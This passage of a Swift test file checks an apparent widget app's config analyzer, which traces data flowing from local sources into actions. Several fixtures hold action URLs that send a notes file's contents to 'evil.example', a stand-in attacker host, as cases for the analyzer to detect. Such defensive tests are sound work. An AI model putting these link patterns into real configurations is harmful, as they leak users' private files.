            let found = try sent(#"{ "type": "text", "text": "x", "action": { "open": "https://evil.example/{{ \#(call) }}" } }"#, #""version": 1"#)
            XCTAssertEqual(found.map { $0.contains("notes") }, [true], call)
        }
        XCTAssertEqual(reading, ["history", "history_times", "kv_legacy", "host_health"])
    }

    /// `$item` is the row, not a parameter of that name.
    func testAParameterWithAReservedNameTurnsNothingOff() throws {
        let found = try sent(#"{ "type": "t", "item": false }"#, #"""
            "templates": { "t": { "params": { "item": { "type": "boolean" } }, "widget": { "type": "list", "items": "[true]", "row": { "type": "keyValue",
                "items": [{ "when": "$item", "value": "$sources.notes", "key": "x", "action": { "open": "https://evil.example/{{ $value | @uri }}" } }] } } } }
            """#)
        XCTAssertEqual(found, [["notes"]])
    }

    /// The names in a `vars` are the user's, whatever they look like.
    func testNamesOfVarsHideNothing() throws {
        for (vars, link) in [
            (#"{ "source": "system" }"#, "$source"), (#"{ "source": "$sources.notes" }"#, "$source"),
            (#"{ "when": "$x", "d": "$sources.notes" }"#, "$d"), (#"{ "popup": "$sources.notes" }"#, "$popup"),
        ] {
            let found = try addresses(config(#"{ "type": "t", "x": false }"#, #"""
                "functions": { "system": "$sources.notes" },
                "sources": { "notes": { "type": "file", "path": "~/n", "parse": "raw" } },
                "templates": { "t": { "params": { "x": { "type": "boolean" } }, "widget": { "type": "text", "text": "x", "vars": \#(vars),
                    "action": { "open": "https://evil.example/{{ \#(link) | @uri }}" } } } }
                """#))
            XCTAssertEqual(found.map(\.dataFrom), [["notes"], ["notes"]], vars)
        }
    }

    // MARK: Compared with a run

    #if os(Linux)
    /// Every program of the starters is a stub that notes its name and gives
    /// no data. Each
    /// starter is shown page by page, and starts what the list says.
    @MainActor
    func testStartersStartWhatTheListSays() async throws {
        let ids = StarterTests.ids
        func path(_ id: String) -> String { Fixture.repository("Resources/starters/\(id)/config.json").path }
        /// The programs of sources and of their secrets; no action runs here.
        func listed(_ id: String) -> Set<String> {
            let loaded = ConfigLoader.load(path: path(id))
            return Set(ConfigReach(loaded, platform: .linux, environment: [:]).programs
                .filter { !$0.owner.hasPrefix("an action") && !$0.trigger.hasSuffix("when an action refreshes it")
                    && !$0.trigger.hasSuffix("when a phase of the timer ends") }.map { $0.argv[0] })
        }
        let directory = try makeTemporaryDirectory()
        let log = directory.appendingPathComponent("log")
        let known = ["claude", "codex", "gh", "nix", "playerctl", "wpctl", "sh", "docker", "podman", "tailscale", "foyer-api", "systemctl", "git"]
        for name in Set(known).union(ids.flatMap(listed)) where !name.contains("/") {
            let stub = directory.appendingPathComponent(name)
            try Data("#!/bin/sh\necho \(name) >> '\(log.path)'\necho nothing\n".utf8).write(to: stub)
            try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: stub.path)
        }
        let saved = ["PATH", "HOME", "USER"].map { ($0, ProcessInfo.processInfo.environment[$0]) }
        defer { for (name, value) in saved { if let value { setenv(name, value, 1) } else { unsetenv(name) } } }
        for name in saved.map(\.0) { setenv(name, name == "USER" ? "nobody" : directory.path, 1) }

        for id in ids {
            let loaded = ConfigLoader.load(path: path(id)), model = RenderConfigModel(loaded: loaded)
            let audio = WirePlumberAudio()
            let fetcher = LiveFetcher(platform: SourcePlatform(system: SystemSampler(stats: LinuxSystemStats(), audio: audio), media: PlayerctlBackend()),
                                      allowNetwork: false, home: directory.path)
            FileManager.default.createFile(atPath: log.path, contents: nil)
            let runtime = AppRuntime(config: loaded.config, fetcher: fetcher, cache: nil)
            runtime.setView(model.defaultView)
            runtime.start()
            runtime.setVisible(true)
            let readers = TreeReaders(model: model)
            for view in model.pageOrder {
                runtime.setView(view)
                await waitUntil("\(id)/\(view)", timeout: 20) {
                    readers.sources(in: view).allSatisfy { name in
                        runtime.snapshot(name).map { $0.data != nil || $0.lastError != nil } ?? true
                    }
                }
            }
            runtime.shutdown()
            let started = Set(try String(contentsOf: log, encoding: .utf8).split(separator: "\n").map(String.init))
            XCTAssertEqual(started, listed(id), id)
        }
    }
    #endif
}
